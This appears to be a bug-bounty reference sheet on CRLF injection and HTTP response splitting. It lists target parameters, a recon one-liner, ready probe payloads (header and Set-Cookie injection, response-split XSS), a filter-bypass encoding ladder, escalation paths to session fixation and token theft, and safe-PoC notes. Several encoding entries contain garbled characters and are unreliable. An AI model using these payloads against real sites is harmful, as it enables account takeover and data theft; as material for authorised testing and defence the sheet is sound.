# CRLF Injection / HTTP Response Splitting — Deep Reference

> When attacker-controlled `\r\n` (`%0d%0a`) reaches a **response header**, you inject headers or split the
> response body. Surface: any param reflected into `Location:`, `Set-Cookie:`, custom `X-*`, or redirects.
> (urllib CRLF #590020, 341▲; Shopify/pitchfork Rack 3 response header injection #2279572, 136▲.)

---

## 0. THE PRIMITIVE

```
Response normally:
  HTTP/1.1 302 Found
  Location: /home?lang=en

Attacker sends ?lang=en%0d%0aSet-Cookie:%20sid=ATTACKER  →
  HTTP/1.1 302 Found
  Location: /home?lang=en
  Set-Cookie: sid=ATTACKER        <-- injected header

Attacker sends ?lang=en%0d%0a%0d%0a<html>...   →
  ...header block ends early, attacker controls the BODY  (response splitting → XSS)
```

---

## 1. WHERE TO LOOK (surface)

```
Location-bound params (redirects):   ?url= ?next= ?return= ?returnUrl= ?redirect= ?redirect_uri=
                                     ?dest= ?destination= ?goto= ?continue= ?r= ?u= ?to= ?callback=
Set-Cookie-bound params:             ?lang= ?locale= ?currency= ?theme= ?ref= ?utm_* (tracking → cookie)
Custom header reflection:            request-id echoes, X-Trace, language/region headers reflected back
Post-auth/logout redirect:           the ?next/?returnTo handed to the login flow
OAuth:                               redirect_uri, state echoed into Location
```
```bash
gau --subs TARGET | grep -iE '(\?|&)(url|next|return|returnurl|redirect|redirect_uri|dest|goto|continue|callback|r|u|to|lang|locale|currency)=' | uro | sort -u
```

---

## 2. PROBES (inject into the param, watch RESPONSE HEADERS)

```
# Add an arbitrary header (cleanest proof):
?next=%0d%0aX-Injected:%20crlf123
# Inject a Set-Cookie (→ session fixation path):
?lang=en%0d%0aSet-Cookie:%20sessionid=ATTACKERFIXED;%20path=/
# Full response split → controlled body (response splitting → XSS):
?url=%0d%0aContent-Length:%200%0d%0a%0d%0aHTTP/1.1%20200%20OK%0d%0aContent-Type:%20text/html%0d%0a%0d%0a<script>alert(document.domain)</script>
# Minimal body-split XSS:
?redirect=javascript%0d%0a%0d%0a<svg/onload=alert(document.domain)>
```
**Confirm** = your injected header/cookie literally appears in the **response header block** (view raw
response in Burp). If it only appears in the body, that's reflected XSS — report as XSS, not CRLF.

---

## 3. ENCODING / FILTER-BYPASS LADDER

Servers/proxies that strip raw CR/LF often miss these. Cycle them:
```
%0d%0a          standard CRLF
%0a             bare LF (many parsers accept LF-only line ends)
%0d             bare CR
%0d%20%0a       CR SP LF
%23%0d%0a       fragment-prefixed (#) to slip past some validators
%25%30%64%25%30%61   double-encoded %0d%0a  (=%250d%250a)
%250d%250a      double URL-encode
\r\n  /  
   literal / unicode escapes (JSON/JS contexts)
%E5%98%8A%E5%98%8D   "ä¸Š" overlong/unicode CR-LF (㨠㨍) — decoded to CR LF by some stacks (classic Nginx/old-stack bypass)
%c4%8d%c4%8a    UTF-8 overlong variants
%0d%0a%09       CRLF + TAB (header folding to evade naive line filters)
```
Context tips: in **path** segments try `/%0d%0a`; in **fragment** the server may still parse pre-decoded;
in **JSON bodies** use `\r\n` literal then see if it lands in a header.

---

## 4. IMPACT ESCALATION (make it pay)

| From | To | How |
|---|---|---|
| `Set-Cookie:` injection | **Session fixation → ATO** | Set a known SID/CSRF cookie before victim authenticates; after login the session you know is authenticated. |
| Header injection | **Cache poisoning** | Inject/alter `Vary`, `Cache-Control`, or a value that becomes part of the cache key → see `cache-poisoning.md`. |
| Response splitting | **Reflected XSS in trusted origin** | Split off a body with `<script>`; runs as TARGET origin → cookie/token theft. |
| `Location:` control | **Open redirect → phishing / OAuth token leak** | Redirect to attacker; if it carries `code`/`token`, you capture it. |
| Injected `Content-Length:`/2nd response | **Desync-adjacent** | A controlled extra response can desync a downstream cache/proxy. |

**Session-fixation chain (safe PoC):**
```
1. Attacker requests ?lang=x%0d%0aSet-Cookie:%20JSESSIONID=FIX123;Path=/  → confirms cookie set.
2. Describe: victim opening the crafted link inherits JSESSIONID=FIX123; after they log in, attacker
   (who knows FIX123) is authenticated as them. PROVE step 1 only; narrate the takeover.
```

---

## 5. CRLF VS HTTP/2

In HTTP/2, `\r\n` in a header value is data, not a delimiter — but a **downgrading edge** that concatenates
h2 headers into an h1 string turns your `\r\n` back into real header breaks. So CRLF that's filtered on the
HTTP/1 path may still fire via the **h2→h1 downgrade** (see `http2-smuggling.md` §3). Always retest a
"patched" CRLF over HTTP/2.

---

## 6. SAFE-POC & FALSE-POSITIVE NOTES

- Prove with a **benign** header (`X-Injected: crlf123`) or a harmless cookie — not a payload that affects
  others.
- Verify the injection is in the **response header block**, reproducible across requests.
- Rule out: the app reflecting your `%0d%0a` *encoded* (no real newline) — that's not CRLF.
- Rule out: a WAF 400 that merely echoes input — needs the header actually emitted by the origin.

---

## 7. REAL-REPORT CALLOUTS

- **urllib CRLF (590020, 341▲)** — library-level CRLF in URL handling → header injection in any app using it.
- **Shopify pitchfork + Rack 3 (2279572, 136▲)** — HTTP **response header injection** at the framework
  layer; a single library bug exposes every downstream app.
- **Cloudflare Origin Rules host_header newlines (1575912, $3,100)** — newline in a CDN config action injected
  into the forwarded request — CRLF at the edge-config layer.
